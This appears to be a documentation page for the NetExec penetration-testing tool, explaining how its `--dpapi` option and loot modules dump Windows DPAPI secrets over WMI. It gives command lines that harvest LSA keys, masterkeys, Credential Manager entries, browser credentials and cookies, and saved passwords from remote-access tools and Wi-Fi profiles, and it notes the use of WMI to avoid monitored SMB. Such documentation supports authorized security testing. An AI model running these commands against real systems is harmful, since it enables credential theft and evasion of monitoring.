---
description: Dump DPAPI credentials using NetExec
---

# Dump DPAPI

You can dump DPAPI credentials over **WMI** with `--dpapi`. NetExec dumps LSA for SYSTEM DPAPI keys, collects user/SYSTEM masterkeys, then loots Credential Manager, Chromium/Firefox browsers, and vaults — useful when SMB is monitored or blocked.

The same `--dpapi` flag is also available on WinRM and MSSQL. DPAPI-backed loot modules that support WMI: `mobaxterm`, `mremoteng`, `rdcman`, `vnc`, `wam`, `wifi` (and `dpapi_hash`).

Optional modifier on WMI: `--dpapi cookies`.

***

#### Usage

### Core DPAPI dump

```bash
nxc wmi <ip> -u user -p 'PASSWORD' --dpapi
```

### DPAPI-backed loot modules

```bash
nxc wmi <ip> -u user -p 'PASSWORD' -M mobaxterm -M mremoteng -M rdcman -M vnc -M wam -M wifi
```

#### References
